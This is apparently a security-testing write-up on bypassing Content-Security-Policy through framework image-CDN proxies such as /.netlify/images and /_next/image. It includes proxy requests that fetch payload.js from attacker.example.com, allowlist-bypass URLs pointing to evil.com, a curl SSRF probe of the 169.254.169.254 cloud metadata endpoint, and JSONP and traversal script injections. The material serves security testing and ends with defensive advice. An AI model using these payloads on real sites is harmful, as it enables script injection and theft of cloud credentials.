# CSP Bypass via CDN Image Proxy and URL Parser Confusion

## Overview

Static site generators expose image optimization endpoints (`/_next/image`, `/.netlify/images`, `/_gatsby/image`, `/_ipx`) accepting `url` param that proxy remote requests. When CDN domain appears in `script-src`, attacker weaponizes proxy to serve arbitrary JS from trusted origin — bypassing even `script-src 'none'`. Browser CSP engine sees trusted CDN origin; backend fetched attacker-controlled content.

## Indicators of Vulnerability

- App built with Next.js, Gatsby, Netlify, Nuxt, or framework with built-in image CDN
- Accessible endpoints: `/_next/image?url=`, `/.netlify/images?url=`, `/_gatsby/image/<url>`, `/_ipx/w_200/<url>`, or generic `/images?src=`, `/resize?url=`
- CDN domain (or wildcard like `*.netlify.app`) in `Content-Security-Policy: script-src`
- Image proxy forwards `Content-Type` from upstream
- No domain allowlist on `url` param, or allowlist bypassable via URL parser confusion

## Variant 1: Open Image Proxy Serving Arbitrary Content-Type

```http
GET /.netlify/images?url=https://attacker.example.com/probe.js HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Content-Type: application/javascript
<!-- CDN forwarded upstream Content-Type -->
```

```html
<script src="https://target.example.com/.netlify/images?url=https://attacker.example.com/payload.js"></script>

<!-- If *.netlify.app in script-src -->
<script src="https://attacker-controlled.netlify.app/.netlify/images?url=https://attacker.example.com/payload.js"></script>
```

**Generic CDN URL patterns:**
```
https://cdn.target.example.com/images?src=ATTACKER_URL
https://images.target.example.com/?url=ATTACKER_URL
https://resize.target.example.com/fetch/ATTACKER_URL
```

## Variant 2: URL Parser Confusion for Domain Allowlist Bypass

| Payload | Validator sees | Fetcher connects to |
|---|---|---|
| `https://allowed.example.com@evil.com/` | `allowed.example.com` (userinfo trick) | `evil.com` |
| `https://allowed.example.com.evil.com/` | may pass suffix match | attacker host |
| `https://allowed.example.com%2F@evil.com/` | percent-encoded slash confusion | `evil.com` |

```http
GET /.netlify/images?url=https://allowed.example.com@evil.com/payload.svg HTTP/1.1
Host: target.example.com
```

```xml
<!-- payload.svg on attacker.example.com -->
<svg xmlns="http://www.w3.org/2000/svg">
  <script>/* executes when SVG loaded as image in page context */</script>
</svg>
```

**SSRF probe:**
```bash
curl "https://target.example.com/.netlify/images?url=http://169.254.169.254/latest/meta-data/"
```

## Variant 3: Trusted CDN Domain with JSONP or Chunk Loading

```html
<!-- JSONP on trusted CDN -->
<script src="https://cdn.target.example.com/api?callback=alert(document.domain)//"></script>

<!-- Webpack chunk path traversal -->
<script src="https://cdn.target.example.com/chunk/../../attacker.js"></script>
```

## Validation

```bash
# 1. ID image CDN endpoints
curl -s "https://target.example.com/" | grep -Eo '/_next/image|/.netlify/images|/_gatsby/image|/_ipx'

# 2. Check for open proxy
curl -v "https://target.example.com/.netlify/images?url=https://example.com/test.js"

# 3. Read CSP
curl -s -I "https://target.example.com/" | grep -i content-security-policy
```

```bash
PROXY_URL="https://target.example.com/.netlify/images?url=https://attacker.example.com/payload.js"
curl -v "$PROXY_URL"
# Confirm: Content-Type: application/javascript
```

**POC:**
```html
<script src="https://target.example.com/.netlify/images?url=https://attacker.example.com/payload.js"></script>
```

**Severity: P2**

## Key Takeaways

- Image CDN proxy endpoints reliable CSP bypass vector when domain in `script-src` — relay arbitrary `Content-Type`.
- URL parser confusion (userinfo `@` trick, suffix matching, percent-encoding) defeats domain allowlists.
- Wildcard CSP entries like `*.netlify.app` multiply attack surface.
- Domain-based allowlisting weaker than nonce/hash; `'strict-dynamic'` removes this surface.
